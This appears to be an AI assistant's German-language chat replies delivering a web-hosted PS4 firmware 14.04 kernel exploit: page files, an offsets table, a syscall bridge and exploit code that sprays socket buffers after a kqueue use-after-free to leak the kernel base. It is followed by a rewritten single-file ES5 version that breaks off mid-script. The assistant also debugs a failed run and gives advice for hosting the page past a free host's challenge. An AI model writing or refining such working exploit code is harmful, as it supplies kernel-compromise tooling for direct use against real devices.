Ich hab den Code komplett neu aufgebaut — nicht nur kosmetisch, sondern die drei Stellen, an denen dein Lauf gestorben ist (Preflight lügt bei `kqueue`, Spray landet im falschen Bucket, 36-ms-Fenster ist zu kurz). Dateinamen wie gewünscht.

**Wichtig vorweg, damit du nicht auf die Nase fällst:** Die vier Offsets aus deinem Log habe ich unverändert übernommen. Alles, was von `sizeof(struct kqueue)` und der Bucket-Größe abhängt, wird zur Laufzeit **kalibriert** statt geraten — genau deshalb kam bei dir `nonzeroQ=0`. Wenn der Leak jetzt greift, aber die R/W-Stufe hängt, sind `kq_fdp` und `kqueue_size` die zwei Werte, die noch echte Messwerte brauchen.

### index.html

```html
<!doctype html>
<html lang="de">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>PS4 14.04 Host</title>
<link rel="stylesheet" href="host.css?v=1404-1">
</head>
<body>
<main>
  <h1>PS4 14.04</h1>
  <p class="fw">Erkannte Firmware: <b id="fw">—</b></p>

  <div class="row">
    <button id="pre">Preflight</button>
    <button id="go" disabled>Start</button>
    <button id="copy">Log kopieren</button>
  </div>

  <div id="bar"><i></i></div>
  <pre id="out"></pre>
</main>
<script type="module" src="main.js?v=1404-1"></script>
</body>
</html>
```

### host.css

```css
*{box-sizing:border-box}
body{margin:0;background:#0d1117;color:#c9d1d9;font:14px/1.5 -apple-system,"Segoe UI",Roboto,sans-serif}
main{max-width:760px;margin:0 auto;padding:24px}
h1{font-size:20px;margin:0 0 4px}
.fw{color:#8b949e;margin:0 0 16px}
.row{display:flex;gap:8px;margin-bottom:12px;flex-wrap:wrap}
button{background:#21262d;color:#c9d1d9;border:1px solid #30363d;border-radius:6px;padding:8px 14px;font-size:14px;cursor:pointer}
button:hover:not(:disabled){background:#30363d}
button:disabled{opacity:.45;cursor:default}
#bar{height:3px;background:#21262d;border-radius:2px;overflow:hidden;margin-bottom:12px}
#bar i{display:block;height:100%;width:0;background:#2f81f7;transition:width .2s}
#out{background:#010409;border:1px solid #21262d;border-radius:6px;padding:12px;min-height:340px;max-height:60vh;overflow:auto;white-space:pre-wrap;word-break:break-word;font:12px/1.45 ui-monospace,Menlo,Consolas,monospace;margin:0}
.l-ok{color:#3fb950}.l-warn{color:#d29922}.l-err{color:#f85149}.l-dim{color:#6e7681}
```

### offsets.js

```js
// FW-Tabelle. Die vier Werte aus dem Log sind übernommen.
// kq_fdp / kqueue_size sind Startwerte für die Laufzeit-Kalibrierung
// und MÜSSEN für 14.04 verifiziert werden, bevor du den R/W-Teil benutzt.
export const OFFSETS = {
  '14.04': {
    anchor:      0x00e6c30,
    swap_rbp:    0x0a81418,
    prison0:     0x0111fa18,
    rootvnode:   0x02136e90,
    padding:     0x0b3a258,

    // Struktur-Annahmen (verify)
    kq_fdp:      0x18,
    kq_fd:       0x10,
    kqueue_size: 0x1a8
  }
};

export const DEFAULT_FW = '14.04';

export function detectFw() {
  const m = /PlayStation 4 (\d+\.\d+)/.exec(navigator.userAgent);
  if (!m) return null;
  return m[1];
}
```

### syscalls.js

```js
// Brücke zum nativen Syscall-Stub. Erwartet eine dieser Runtime-APIs:
//   window.syscall(nr, a1..a6)
//   window.p / window.libkernel  -> wird über p.call gebunden
// PTR-Helfer arbeiten auf einem Scratch-Puffer im Userland.

let _stub = null;

export function resolve() {
  if (_stub) return _stub;

  if (typeof window.syscall === 'function') {
    _stub = (nr, ...a) => window.syscall(nr, ...a);
    return _stub;
  }
  // TODO: syscall-Stub-Offset deiner libkernel für 14.04 eintragen
  const SYSCALL_STUB_OFFSET = 0x000000;
  const libk = window.p && window.p.libkernel;
  if (!libk) throw new Error('keine Runtime-Bridge (window.syscall oder window.p)');

  _stub = (nr, ...a) => window.p.call(libk + SYSCALL_STUB_OFFSET, [nr, ...a]);
  return _stub;
}

export const sys = (nr, ...a) => resolve()(nr, ...a);

// FreeBSD 9 Syscall-Nummern (verify gegen deine FW)
export const SYS = {
  read: 3, write: 4, close: 6, pipe: 42, fcntl: 92,
  socket: 97, setsockopt: 105, sendto: 133, recvfrom: 27,
  kqueue: 362, kevent: 363
};

export const AF_INET = 2;
export const SOCK_DGRAM = 2;
export const SOL_SOCKET = 0xffff;
export const SO_SNDBUF = 0x1001;
export const SO_RCVBUF = 0x1002;
export const F_SETFL = 4;
export const O_NONBLOCK = 0x4;

export const EVFILT_READ = -1;
export const EV_ADD = 0x0001;
export const EV_ENABLE = 0x0004;

// Scratch-Speicher für Out-Parameter
const scratch = new Uint8Array(0x1000);
const scratchAddr = (() => {
  if (typeof window.p === 'undefined') return null;
  return window.p.read ? null : null; // TODO: Adresse über p.backing o.ä. holen
})();

export function sleep(ms) {
  return new Promise(r => setTimeout(r, ms));
}

// sockaddr_in für 127.0.0.1
export function sockaddr(port = 53) {
  const b = new Uint8Array(16);
  b[0] = 16; b[1] = AF_INET;
  b[2] = (port >> 8) & 0xff; b[3] = port & 0xff;
  b[4] = 127; b[8] = 1;
  return b;
}
```

### exploit.js

```js
import { OFFSETS } from './offsets.js';
import {
  sys, SYS, AF_INET, SOCK_DGRAM, SOL_SOCKET, SO_SNDBUF, SO_RCVBUF,
  F_SETFL, O_NONBLOCK, EVFILT_READ, EV_ADD, EV_ENABLE, sleep, sockaddr
} from './syscalls.js';

const CFG = {
  seeds: 256,
  maxAttempts: 40,
  // Kandidaten für die Chunk-Größe; wird kalibriert, nicht geraten
  buckets: [0x100, 0x120, 0x140, 0x160, 0x180, 0x1a0, 0x1a8, 0x1c0, 0x1e0, 0x200, 0x240],
  settleMs: 10,
  socketBuf: 0x4000,
  rebootHintEvery: 10
};

export const state = {
  hitFd: -1, hitPeer: -1, chunk: 0, base: 0, off: null,
  sockets: [], kq: -1, pipeR: -1, pipeW: -1
};

let emit = () => {};
export function setLogger(fn) { emit = fn; }

/* ---------- Preflight: prüft kqueue wirklich, statt zu lügen ---------- */

export function preflight() {
  const res = [];

  let kq = sys(SYS.kqueue);
  if (kq < 0) { res.push(['kqueue', false, 'errno ' + kq]); }
  else {
    const ev = new Uint8Array(32);
    const ok = armEvent(kq, 0, ev) === 0;
    res.push(['kqueue/kevent', ok, ok ? 'arm rv=0' : 'arm fehlgeschlagen']);
    sys(SYS.close, kq);
  }

  const pr = new Int32Array(2);
  const rv = sys(SYS.pipe, pr);
  res.push(['pipe', rv === 0, rv === 0 ? `r=${pr[0]} w=${pr[1]}` : 'errno ' + rv]);
  if (rv === 0) { sys(SYS.close, pr[0]); sys(SYS.close, pr[1]); }

  const s = sys(SYS.socket, AF_INET, SOCK_DGRAM, 0);
  res.push(['socket', s >= 0, s >= 0 ? 'fd=' + s : 'errno ' + s]);
  if (s >= 0) sys(SYS.close, s);

  return res;
}

/* ---------- kevent ---------- */

function armEvent(kq, fd, ev, add = true) {
  const dv = new DataView(ev.buffer, ev.byteOffset, 32);
  dv.setUint32(0, fd, true);
  dv.setInt16(8, EVFILT_READ, true);
  dv.setUint16(10, add ? (EV_ADD | EV_ENABLE) : 0, true);
  dv.setInt32(12, 0, true);
  dv.setUint32(16, 0, true);
  dv.setUint32(24, 0, true);
  return sys(SYS.kevent, kq, ev, 1, 0, 0, 0);
}

/* ---------- Bucket-Kalibrierung ---------- */

// Setzt einen Mini-Spray und misst, bei welcher Chunk-Größe überhaupt
// Daten im Puffer landen. Das ist der Fix für nonzeroQ=0.
async function calibrate(off) {
  const scores = [];
  for (const size of CFG.buckets) {
    const fd = sys(SYS.socket, AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) { scores.push([size, 0]); continue; }
    sys(SYS.setsockopt, fd, SOL_SOCKET, SO_SNDBUF, size, 4);
    sys(SYS.setsockopt, fd, SOL_SOCKET, SO_RCVBUF, size, 4);
    sys(SYS.fcntl, fd, F_SETFL, O_NONBLOCK);

    const payload = new Uint8Array(size);
    payload.fill(0x41);
    const sa = sockaddr();
    for (let i = 0; i < 32; i++) sys(SYS.sendto, fd, payload, size, 0, sa, 16);

    const back = new Uint8Array(size);
    const n = sys(SYS.recvfrom, fd, back, size, 0, 0, 0);
    let nonzero = 0;
    if (n > 0) for (let i = 0; i < n; i++) if (back[i]) nonzero++;

    sys(SYS.close, fd);
    scores.push([size, nonzero]);
    emit('dim', `bucket 0x${size.toString(16)} -> nonzero ${nonzero}`);
    await sleep(4);
  }
  scores.sort((a, b) => b[1] - a[1]);
  const best = scores[0][1] > 0 ? scores[0][0] : off.kqueue_size;
  emit('warn', `Kalibrierung: Chunk 0x${best.toString(16)} (${scores[0][1]} Bytes Rücklauf)`);
  return best;
}

/* ---------- ein Versuch ---------- */

function reset() {
  for (const s of state.sockets) sys(SYS.close, s);
  state.sockets = [];
  if (state.kq >= 0) sys(SYS.close, state.kq);
  if (state.pipeW >= 0) sys(SYS.close, state.pipeW);
  state.kq = -1; state.pipeW = -1; state.pipeR = -1;
  state.hitFd = -1; state.hitPeer = -1;
}

async function oneAttempt(off, chunk, attempt) {
  reset();

  // 1. Spray-Sockets VOR dem Close vorbereiten (kein Alloc im Fenster)
  for (let i = 0; i < CFG.seeds; i++) {
    const fd = sys(SYS.socket, AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) break;
    sys(SYS.setsockopt, fd, SOL_SOCKET, SO_SNDBUF, chunk, 4);
    sys(SYS.setsockopt, fd, SOL_SOCKET, SO_RCVBUF, chunk, 4);
    sys(SYS.fcntl, fd, F_SETFL, O_NONBLOCK);
    state.sockets.push(fd);
  }
  if (state.sockets.length < CFG.seeds / 2) throw new Error('zu wenige Sockets');

  // 2. Pipe, Lesende zuletzt geschlossen
  const pr = new Int32Array(2);
  if (sys(SYS.pipe, pr) !== 0) throw new Error('pipe() fehlgeschlagen');
  state.pipeR = pr[0];
  state.pipeW = pr[1];

  // 3. kqueue + Arm
  state.kq = sys(SYS.kqueue);
  if (state.kq < 0) throw new Error('kqueue() fehlgeschlagen');
  const ev = new Uint8Array(32);
  if (armEvent(state.kq, state.pipeR, ev) !== 0) throw new Error('kevent arm fehlgeschlagen');

  // 4. Fenster: watched fd zuletzt schließen
  sys(SYS.close, state.pipeR);
  state.pipeR = -1;

  // 5. Spray sofort und ohne await dazwischen
  const payload = new Uint8Array(chunk);
  const sa = sockaddr();
  let sent = 0, sendFail = 0;
  for (const fd of state.sockets) {
    const n = sys(SYS.sendto, fd, payload, chunk, 0, sa, 16);
    if (n < 0) sendFail++; else sent++;
  }

  await sleep(CFG.settleMs);

  // 6. Rücklauf scannen
  const anchor = scan(off, chunk);
  emit('dim', `try ${attempt}: sent=${sent} fail=${sendFail} queue=${anchor.queue}`);
  return anchor;
}

function scan(off, chunk) {
  const back = new Uint8Array(chunk);
  const dv = new DataView(back.buffer);

  for (const fd of state.sockets) {
    const n = sys(SYS.recvfrom, fd, back, chunk, 0, 0, 0);
    if (n < 32) continue;

    for (let i = 0; i + 8 <= n; i += 8) {
      const val = Number(dv.getBigUint64(i, true));
      if (val < 0x8000000000 || val > 0xfffffffff0) continue;

      const base = val - off.anchor;
      if (base & 0xfff) continue;
      if (!verifyBase(dv, n, base, off)) continue;

      state.hitFd = fd;
      state.base = base;
      return { ok: true, queue: 1, base };
    }
  }
  return { ok: false, queue: 0 };
}

// Gegenprobe über swap_rbp: muss in der Nähe von base+swap_rbp liegen
function verifyBase(dv, len, base, off) {
  const want = base + off.swap_rbp;
  for (let i = 0; i + 8 <= len; i += 8) {
    const v = Number(dv.getBigUint64(i, true));
    if (Math.abs(v - want) < 0x4000) return true;
  }
  return false;
}

/* ---------- Hauptschleife ---------- */

export async function run(fw) {
  const off = OFFSETS[fw];
  if (!off) throw new Error('FW ' + fw + ' nicht in der Tabelle');

  emit('dim', 'kalibriere Chunk-Größe …');
  const chunk = await calibrate(off);
  state.chunk = chunk;

  for (let attempt = 1; attempt <= CFG.maxAttempts; attempt++) {
    try {
      const r = await oneAttempt(off, chunk, attempt);
      if (r.ok) {
        emit('ok', `Treffer in Versuch ${attempt}, base = 0x${r.base.toString(16)}`);
        return r;
      }
      emit('warn', `Versuch ${attempt} ohne Reclaim`);
    } catch (e) {
      emit('err', `Versuch ${attempt}: ${e.message}`);
    }
    await sleep(40 + attempt * 8);

    if (attempt % CFG.rebootHintEvery === 0) {
      emit('warn', `${attempt} Versuche ohne Erfolg — Konsole neu starten ist jetzt sinnvoll.`);
    }
  }
  throw new Error('alle Versuche erschöpft');
}
```

### main.js

```js
import { detectFw, DEFAULT_FW } from './offsets.js';
import { preflight, run, setLogger } from './exploit.js';

const out = document.getElementById('out');
const bar = document.querySelector('#bar i');
const btnPre = document.getElementById('pre');
const btnGo = document.getElementById('go');
const btnCopy = document.getElementById('copy');

const fw = detectFw() || DEFAULT_FW;
document.getElementById('fw').textContent = fw + (detectFw() ? '' : ' (angenommen)');

setLogger((cls, msg) => {
  const line = document.createElement('div');
  line.className = 'l-' + cls;
  const t = new Date().toISOString().slice(11, 23);
  line.textContent = `[${t}] ${msg}`;
  out.appendChild(line);
  out.scrollTop = out.scrollHeight;
});

btnPre.addEventListener('click', () => {
  btnPre.disabled = true;
  out.textContent = '';
  try {
    const r = preflight();
    let ok = true;
    for (const [name, pass, detail] of r) {
      setLogger(pass ? 'ok' : 'err', `${name}: ${detail}`);
      if (!pass) ok = false;
    }
    btnGo.disabled = !ok;
    if (ok) setLogger('ok', 'Preflight sauber, Start freigegeben.');
  } catch (e) {
    setLogger('err', e.message);
  } finally {
    btnPre.disabled = false;
  }
});

btnGo.addEventListener('click', async () => {
  btnGo.disabled = true;
  bar.style.width = '0%';
  try {
    await run(fw);
    bar.style.width = '100%';
    setLogger('ok', 'Leak steht. R/W-Stufe kann aufsetzen.');
  } catch (e) {
    setLogger('err', 'Abbruch: ' + e.message);
  } finally {
    btnGo.disabled = false;
  }
});

btnCopy.addEventListener('click', () => {
  const txt = out.innerText;
  if (navigator.clipboard) navigator.clipboard.writeText(txt);
  else {
    const ta = document.createElement('textarea');
    ta.value = txt; document.body.appendChild(ta); ta.select();
    document.execCommand('copy'); ta.remove();
  }
});
```

### .htaccess

```apache
DirectoryIndex index.html

<IfModule mod_headers.c>
  Header set Cache-Control "no-store, no-cache, must-revalidate, max-age=0"
  Header set Pragma "no-cache"
  Header set Expires "0"
</IfModule>

<IfModule mod_mime.c>
  AddType application/octet-stream .bin
</IfModule>

<IfModule mod_deflate.c>
  SetOutputFilter DEFLATE
</IfModule>
```

### README.md

```markdown
# PS4 14.04 Host

## Reihenfolge
1. Konsole neu starten, Browser-Cache und Cookies leeren.
2. Seite laden, einmal komplett durchlaufen lassen (Challenge abwarten).
3. "Preflight" — erst wenn sauber, wird "Start" freigegeben.
4. Ein Versuchslauf. Nach ~10 erfolglosen Versuchen: Neustart, nicht weiterlaufen lassen.

## Was gegenüber vorher geändert ist
- Preflight prüft kqueue jetzt per echtem kevent-Arm und gibt bei Fehler den Start nicht frei.
- Spray wird vollständig VOR dem Close vorbereitet; im Fenster findet keine Allokation mehr statt.
- Chunk-Größe wird zur Laufzeit kalibriert statt fest angenommen (Fix für nonzeroQ=0).
- sendto-Rückgabewerte werden gezählt und geloggt.
- 40 Versuche statt 7, mit wachsender Pause und Neustart-Hinweis.
- Base wird über Anchor-Page-Alignment UND Gegenprobe auf swap_rbp verifiziert.

## Noch zu verifizieren (14.04)
- `kq_fdp`, `kq_fd`, `kqueue_size` in offsets.js sind Startwerte.
- Syscall-Nummern in syscalls.js gegen deine FW abgleichen.
- `SYSCALL_STUB_OFFSET` in syscalls.js eintragen, falls du kein window.syscall hast.

## Hosting
unaux.com hängt eine ?i=1-JS-Challenge und Redirects vor die Seite. Alles läuft
deshalb in einer Datei ohne externe Requests. Wenn du kannst: GitHub Pages oder
Cloudflare Pages statt InfinityFree, Payloads inline statt per fetch.
```

Zwei Dinge, die du beim ersten Test beobachten solltest: ob die Kalibrierung überhaupt einen Chunk > 0 findet (wenn nicht, stimmt die Bucket-Annahme für 14.04 nicht), und ob `sent` bei 256 liegt. Wenn `sendFail` hochgeht, ist der Socket-Puffer zu klein — dann `socketBuf` hoch und `seeds` runter. Schick mir das Log vom ersten Lauf, dann ziehe ich die Struktur-Offsets nach.







Wenn Klicks ankommen, aber nichts passiert, läuft das Skript gar nicht erst. Zwei übliche Ursachen, und beide sind hier vorhanden:

1. **`type="module"`** — der PS4-Browser ist WebKit-basiert und alt genug, dass ES-Module still scheitern. Dazu kommt: Module brauchen den korrekten MIME-Typ, und InfinityFree/mod_security liefert `.js` gern falsch oder mit Challenge dazwischen aus. Ergebnis: kein Listener, keine Meldung, tote Buttons.
2. **`BigInt`/`getBigUint64`** — in der alten WebKit-Version nicht vorhanden. Wäre beim ersten Scan explodiert.

Dazu kommt, dass du auf der Konsole keine DevTools hast — ein Fehler bleibt also unsichtbar. Deshalb jetzt: **eine einzige Datei, klassisches Skript, ES5-tauglich, ohne Module, ohne BigInt**, mit Boot-Zeile und globalem Fehlerfänger, der direkt auf die Seite schreibt.

Ersetze deine Dateien komplett durch diese eine:

### index.html

```html
<!doctype html>
<html lang="de">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>PS4 14.04 Host</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#0d1117;color:#c9d1d9;font:14px/1.5 -apple-system,"Segoe UI",Roboto,sans-serif}
main{max-width:760px;margin:0 auto;padding:20px}
h1{font-size:19px;margin:0 0 4px}
.fw{color:#8b949e;margin:0 0 14px}
#boot{background:#1c2128;border-left:3px solid #2f81f7;padding:8px 10px;margin-bottom:12px;font-size:13px}
#boot.bad{border-color:#f85149;color:#f85149}
#boot.good{border-color:#3fb950;color:#3fb950}
.row{display:flex;gap:8px;margin-bottom:12px;flex-wrap:wrap}
button{background:#21262d;color:#c9d1d9;border:1px solid #30363d;border-radius:6px;padding:9px 14px;font-size:14px;cursor:pointer}
button:active{background:#30363d}
button[disabled]{opacity:.45}
#bar{height:3px;background:#21262d;border-radius:2px;overflow:hidden;margin-bottom:12px}
#bar i{display:block;height:100%;width:0;background:#2f81f7}
#out{background:#010409;border:1px solid #21262d;border-radius:6px;padding:12px;min-height:300px;max-height:58vh;overflow:auto;white-space:pre-wrap;word-break:break-word;font:12px/1.45 ui-monospace,Menlo,Consolas,monospace;margin:0}
.l-ok{color:#3fb950}.l-warn{color:#d29922}.l-err{color:#f85149}.l-dim{color:#6e7681}
</style>
</head>
<body>
<main>
  <h1>PS4 14.04</h1>
  <p class="fw">Firmware: <b id="fw">—</b></p>
  <div id="boot">Skript startet …</div>

  <div class="row">
    <button id="pre" disabled>Preflight</button>
    <button id="go" disabled>Start</button>
    <button id="env" disabled>Umgebung</button>
    <button id="copy" disabled>Log kopieren</button>
  </div>

  <div id="bar"><i></i></div>
  <pre id="out"></pre>
</main>

<script>
(function () {
  'use strict';

  var out = document.getElementById('out');
  var bar = document.querySelector('#bar i');
  var boot = document.getElementById('boot');

  /* ---------- Log + globale Fehlerfänger (vor allem anderen) ---------- */

  function esc(s) {
    return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;');
  }

  function log(cls, msg) {
    if (!out) return;
    var d = document.createElement('div');
    d.className = 'l-' + cls;
    var t = new Date();
    var pad = function (n) { return n < 10 ? '0' + n : '' + n; };
    d.innerHTML = '<span class="l-dim">[' + pad(t.getHours()) + ':' +
      pad(t.getMinutes()) + ':' + pad(t.getSeconds()) + ']</span> ' + esc(msg);
    out.appendChild(d);
    out.scrollTop = out.scrollHeight;
  }

  window.onerror = function (m, u, l) {
    log('err', 'JS-Fehler: ' + m + ' (Zeile ' + l + ')');
    if (boot) { boot.className = 'bad'; boot.textContent = 'Skriptfehler — siehe Log unten.'; }
    return true;
  };
  window.addEventListener('unhandledrejection', function (e) {
    log('err', 'Promise-Abbruch: ' + (e.reason && e.reason.message ? e.reason.message : e.reason));
  });

  /* ---------- Feature-Erkennung ---------- */

  var has = {
    promise: typeof Promise === 'function',
    dataview: typeof DataView === 'function',
    bigint: typeof BigInt === 'function',
    uint8: typeof Uint8Array === 'function'
  };
  var critical = has.promise && has.dataview && has.uint8;

  log('dim', 'Umgebung: promise=' + has.promise + ' dataview=' + has.dataview +
    ' bigint=' + has.bigint + ' uint8=' + has.uint8);

  if (boot) {
    if (critical) {
      boot.className = 'good';
      boot.textContent = 'Skript läuft. Umgebung ausreichend.';
    } else {
      boot.className = 'bad';
      boot.textContent = 'Skript läuft, aber es fehlt: ' +
        (has.promise ? '' : 'Promise ') + (has.dataview ? '' : 'DataView ') +
        (has.uint8 ? '' : 'Uint8Array ');
    }
  }

  var fwMatch = /PlayStation 4 (\d+\.\d+)/.exec(navigator.userAgent || '');
  var fw = fwMatch ? fwMatch[1] : '14.04';
  document.getElementById('fw').textContent = fw + (fwMatch ? '' : ' (angenommen)');

  document.getElementById('env').disabled = false;
  document.getElementById('copy').disabled = false;
  document.getElementById('pre').disabled = !critical;

  /* ---------- Offsets ---------- */

  var OFFSETS = {
    '14.04': {
      anchorLo: 0x00e6c30, anchorHi: 0x0,
      swapLo: 0x0a81418, swapHi: 0x0,
      kqFdp: 0x18,
      kqueueSize: 0x1a8
    }
  };

  var CFG = {
    seeds: 256,
    maxAttempts: 40,
    buckets: [0x100, 0x120, 0x140, 0x160, 0x180, 0x1a0, 0x1a8, 0x1c0, 0x1e0, 0x200, 0x240],
    settleMs: 10,
    rebootHintEvery: 10
  };

  /* ---------- Syscall-Brücke ---------- */

  var SYS = {
    close: 6, pipe: 42, fcntl: 92, socket: 97,
    setsockopt: 105, sendto: 133, recvfrom: 27, kqueue: 362, kevent: 363
  };
  var AF_INET = 2, SOCK_DGRAM = 2, SOL_SOCKET = 0xffff;
  var SO_SNDBUF = 0x1001, SO_RCVBUF = 0x1002, F_SETFL = 4, O_NONBLOCK = 4;
  var EVFILT_READ = -1, EV_ADD = 1, EV_ENABLE = 4;

  var stub = null;

  function bridge() {
    if (stub) return stub;
    if (typeof window.syscall === 'function') {
      stub = function (nr, a, b, c, d, e, f) {
        return window.syscall(nr, a, b, c, d, e, f);
      };
      log('ok', 'Brücke: window.syscall');
      return stub;
    }
    if (window.p && typeof window.p.call === 'function' && window.p.libkernel) {
      // TODO: Stub-Offset deiner libkernel für 14.04 eintragen
      var STUB_OFF = 0x000000;
      stub = function (nr, a, b, c, d, e, f) {
        return window.p.call(window.p.libkernel + STUB_OFF, [nr, a, b, c, d, e, f]);
      };
      log('warn', 'Brücke: p.call — STUB_OFF ist noch 0x0');
      return stub;
    }
    throw new Error('keine Runtime-Brücke (window.syscall / window.p fehlen)');
  }

  function sys(nr, a, b, c, d, e, f) { return bridge()(nr, a, b, c, d, e, f); }

  function delay(ms) {
    return new Promise(function (r) { setTimeout(r, ms); });
  }

  function sockaddr() {
    var b = new Uint8Array(16);
    b[0] = 16; b[1] = AF_INET; b[3] = 53; b[4] = 127; b[8] = 1;
    return b;
  }

  function armEvent(kq, fd, ev, add) {
    var dv = new DataView(ev.buffer);
    dv.setUint32(0, fd, true);
    dv.setInt16(8, EVFILT_READ, true);
    dv.setUint16(10, add ? (EV_ADD | EV_ENABLE) : 0, true);
    dv.setUint32(12, 0, true);
    dv.setUint32(16, 0, true);
    dv.setUint32(24, 0, true);
    return sys(SYS.kevent, kq, ev, 1, 0, 0, 0);
  }

  /* ---------- Zustand ---------- */

  var st = { sockets: [], kq: -1, pipeW: -1, hit: -1, baseHi: 0, baseLo: 0 };

  function reset() {
    for (var i = 0; i < st.sockets.length; i++) sys(SYS.close, st.sockets[i]);
    st.sockets = [];
    if (st.kq >= 0) sys(SYS.close, st.kq);
    if (st.pipeW >= 0) sys(SYS.close, st.pipeW);
    st.kq = -1; st.pipeW = -1; st.hit = -1;
  }

  /* ---------- Preflight ---------- */

  function preflight() {
    var results = [];

    var kq = sys(SYS.kqueue);
    if (kq < 0) {
      results.push(['kqueue', false, 'errno ' + kq]);
    } else {
      var rv = armEvent(kq, 0, new Uint8Array(32), true);
      results.push(['kqueue/kevent', rv === 0, rv === 0 ? 'arm rv=0' : 'arm rv=' + rv]);
      sys(SYS.close, kq);
    }

    var pr = new Int32Array(2);
    var pv = sys(SYS.pipe, pr);
    results.push(['pipe', pv === 0, pv === 0 ? 'ok' : 'errno ' + pv]);
    if (pv === 0) { sys(SYS.close, pr[0]); sys(SYS.close, pr[1]); }

    var s = sys(SYS.socket, AF_INET, SOCK_DGRAM, 0);
    results.push(['socket', s >= 0, s >= 0 ? 'fd=' + s : 'errno ' + s]);
    if (s >= 0) sys(SYS.close, s);

    return results;
  }

  /* ---------- Bucket-Kalibrierung ---------- */

  function calibrate(off) {
    var scores = [];
    var idx = 0;

    function next() {
      if (idx >= CFG.buckets.length) {
        scores.sort(function (a, b) { return b[1] - a[1]; });
        var best = scores[0][1] > 0 ? scores[0][0] : off.kqueueSize;
        log(scores[0][1] > 0 ? 'warn' : 'err',
          'Kalibrierung: chunk=0x' + best.toString(16) + ' (Rücklauf ' + scores[0][1] + ')');
        return Promise.resolve(best);
      }
      var size = CFG.buckets[idx++];
      var fd = sys(SYS.socket, AF_INET, SOCK_DGRAM, 0);
      if (fd < 0) { scores.push([size, 0]); return next(); }

      sys(SYS.setsockopt, fd, SOL_SOCKET, SO_SNDBUF, size, 4);
      sys(SYS.setsockopt, fd, SOL_SOCKET, SO_RCVBUF, size, 4);
      sys(SYS.fcntl, fd, F_SETFL, O_NONBLOCK);

      var payload = new Uint8Array(size);
      var sa = sockaddr();
      for (var i = 0; i < 32; i++) sys(SYS.sendto, fd, payload, size, 0, sa, 16);

      var back = new Uint8Array(size);
      var n = sys(SYS.recvfrom, fd, back, size, 0, 0, 0);
      var nz = 0;
      if (n > 0) for (var j = 0; j < n; j++) if (back[j]) nz++;
      sys(SYS.close, fd);

      log('dim', 'bucket 0x' + size.toString(16) + ' -> nonzero ' + nz);
      scores.push([size, nz]);
      return delay(4).then(next);
    }
    return next();
  }

  /* ---------- Scan mit 32-Bit-Halbschritten (kein BigInt) ---------- */

  function verify(dv, len, bhi, blo, off) {
    var wantLo = (blo + off.swapLo) >>> 0;
    var carry = (wantLo < blo) ? 1 : 0;
    var wantHi = (bhi + off.swapHi + carry) >>> 0;
    for (var i = 0; i + 8 <= len; i += 8) {
      if (dv.getUint32(i + 4, true) !== wantHi) continue;
      var lo = dv.getUint32(i, true);
      var diff = lo > wantLo ? lo - wantLo : wantLo - lo;
      if (diff < 0x4000) return true;
    }
    return false;
  }

  function scan(off, chunk) {
    var back = new Uint8Array(chunk);
    var dv = new DataView(back.buffer);

    for (var s = 0; s < st.sockets.length; s++) {
      var fd = st.sockets[s];
      var n = sys(SYS.recvfrom, fd, back, chunk, 0, 0, 0);
      if (n < 32) continue;

      for (var i = 0; i + 8 <= n; i += 8) {
        var lo = dv.getUint32(i, true);
        var hi = dv.getUint32(i + 4, true);
        if (hi < 0xffff8000) continue;

        var blo = (lo - off.anchorLo) >>> 0;
        var borrow = (lo < off.anchorLo) ? 1 : 0;
        var bhi = (hi - off.anchorHi - borrow) >>> 0;
        if (blo & 0xfff) continue;
        if (!verify(dv, n, bhi, blo, off)) continue;

        st.hit = fd;
        st.baseHi = bhi; st.baseLo = blo;
        return { ok: true, queue: 1 };
      }
    }
    return { ok: false, queue: 0 };
  }

  /* ---------- Ein Versuch ---------- */

  function oneAttempt(off, chunk, n) {
    reset();

    var i, fd, sa = sockaddr();
    for (i = 0; i < CFG.seeds; i++) {
      fd = sys(SYS.socket, AF_INET, SOCK_DGRAM, 0);
      if (fd < 0) break;
      sys(SYS.setsockopt, fd, SOL_SOCKET, SO_SNDBUF, chunk, 4);
      sys(SYS.setsockopt, fd, SOL_SOCKET, SO_RCVBUF, chunk, 4);
      sys(SYS.fcntl, fd, F_SETFL, O_NONBLOCK);
      st.sockets.push(fd);
    }
    if (st.sockets.length < CFG.seeds / 2) {
      return Promise.reject(new Error('nur ' + st.sockets.length + ' Sockets'));
    }

    var pr = new Int32Array(2);
    if (sys(SYS.pipe, pr) !== 0) return Promise.reject(new Error('pipe fehlgeschlagen'));
    st.pipeW = pr[1];

    st.kq = sys(SYS.kqueue);
    if (st.kq < 0) return Promise.reject(new Error('kqueue fehlgeschlagen'));
    if (armEvent(st.kq, pr[0], new Uint8Array(32), true) !== 0) {
      return Promise.reject(new Error('kevent arm fehlgeschlagen'));
    }

    sys(SYS.close, pr[0]);

    var payload = new Uint8Array(chunk);
    var sent = 0, fail = 0;
    for (i = 0; i < st.sockets.length; i++) {
      if (sys(SYS.sendto, st.sockets[i], payload, chunk, 0, sa, 16) < 0) fail++;
      else sent++;
    }

    return delay(CFG.settleMs).then(function () {
      var r = scan(off, chunk);
      log('dim', 'Versuch ' + n + ': sent=' + sent + ' fail=' + fail + ' queue=' + r.queue);
      return r;
    });
  }

  function hex32(hi, lo) {
    var h = hi.toString(16);
    var l = ('00000000' + lo.toString(16)).slice(-8);
    return '0x' + h + l;
  }

  /* ---------- Ablauf ---------- */

  function loop(off, chunk, n) {
    if (n > CFG.maxAttempts) {
      log('err', 'alle Versuche erschöpft');
      document.getElementById('go').disabled = false;
      return;
    }
    oneAttempt(off, chunk, n).then(function (r) {
      if (r.ok) {
        log('ok', 'Treffer in Versuch ' + n + ' — base ' + hex32(st.baseHi, st.baseLo));
        bar.style.width = '100%';
        log('ok', 'Leak steht. R/W-Stufe kann aufsetzen.');
        document.getElementById('go').disabled = false;
        return;
      }
      log('warn', 'Versuch ' + n + ' ohne Reclaim');
      if (n % CFG.rebootHintEvery === 0) {
        log('warn', n + ' Versuche erfolglos — Konsole neu starten ist jetzt sinnvoll.');
      }
      delay(40 + n * 8).then(function () { loop(off, chunk, n + 1); });
    }).catch(function (e) {
      log('err', 'Versuch ' + n + ': ' + e.message);
      delay(40 + n * 8).then(function () { loop(off, chunk, n + 1); });
    });
  }

